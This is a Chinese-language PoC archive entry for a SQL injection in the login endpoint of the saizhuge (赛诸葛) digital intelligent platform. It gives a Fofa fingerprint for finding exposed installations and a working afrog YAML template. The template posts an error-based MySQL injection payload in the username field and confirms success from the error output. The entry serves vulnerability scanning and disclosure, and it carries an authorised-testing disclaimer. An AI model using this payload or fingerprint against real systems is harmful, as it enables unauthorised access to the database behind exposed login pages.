---
title: 'saizhuge-login-sqli: 赛诸葛数字化智能中台系统 login SQL注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: saizhuge
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/saizhuge-login-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Ouj_dQXT5PTm62JT_lSi_ZqrKvWxg1E2BG__Zum1xlgG6X9_fHCUyPoSwUE7yiMwlJLYd-qHQ3KCAPGG5lzcxcudzFDKppw_7LRRHmBBofggo3amUbtvT--kjBh2p9Y717s
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%B5%9B%E8%AF%B8%E8%91%9B/%E8%B5%9B%E8%AF%B8%E8%91%9B%E6%95%B0%E5%AD%97%E5%8C%96%E6%99%BA%E8%83%BD%E4%B8%AD%E5%8F%B0%E7%B3%BB%E7%BB%9Flogin%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3709824.html
- https://www.tutusec.com/1173.html
- https://www.ddpoc.com/DVB-2024-8650.html
- https://cn-sec.com/archives/3608879.html
---

# saizhuge-login-sqli: 赛诸葛数字化智能中台系统 login SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ouj_dQXT5PTm62JT_lSi_ZqrKvWxg1E2BG__Zum1xlgG6X9_fHCUyPoSwUE7yiMwlJLYd-qHQ3KCAPGG5lzcxcudzFDKppw_7LRRHmBBofggo3amUbtvT--kjBh2p9Y717s) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：saizhuge
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: body="static/index/image/login_left.png" || icon_hash="1056416905"

## PoC

```yaml
id: saizhuge-login-sqli

info:
  name: 赛诸葛数字化智能中台系统 login SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    Fofa: body="static/index/image/login_left.png" || icon_hash="1056416905"
  reference:
    - https://mp.weixin.qq.com/s/5D76h-wiJpXf_jLlcWCD0w
  tags: saizhuge,sqli
  created: 2024/12/31

set:
  randint: randomInt(1000, 9999)
rules:
  r0:
    request:
      method: POST
      path: /login
      body: username=1')) AND GTID_SUBSET(CONCAT(0x7e,(SELECT (ELT(3469=3469,md5({{randint}})))),0x7e),3469) AND (('fOfY'='fOfY&loginType=1&password=bbb8aae57c104cda40c93843ad5e6db8&phone_head=86&wx_openid=&member=
    expression: response.status == 500 && response.body.bcontains(b'SQLSTATE') && response.body.bcontains(bytes(md5(string(randint))))
expression: r0()
```

独立文件：[`pocs/2025/2025_saizhuge-login-sqli-赛诸葛数字化智能中台系统-login-sql注入.yaml`](../../pocs/2025/2025_saizhuge-login-sqli-赛诸葛数字化智能中台系统-login-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/saizhuge-login-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%B5%9B%E8%AF%B8%E8%91%9B/%E8%B5%9B%E8%AF%B8%E8%91%9B%E6%95%B0%E5%AD%97%E5%8C%96%E6%99%BA%E8%83%BD%E4%B8%AD%E5%8F%B0%E7%B3%BB%E7%BB%9Flogin%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3709824.html
- https://www.tutusec.com/1173.html
- https://www.ddpoc.com/DVB-2024-8650.html
- https://cn-sec.com/archives/3608879.html
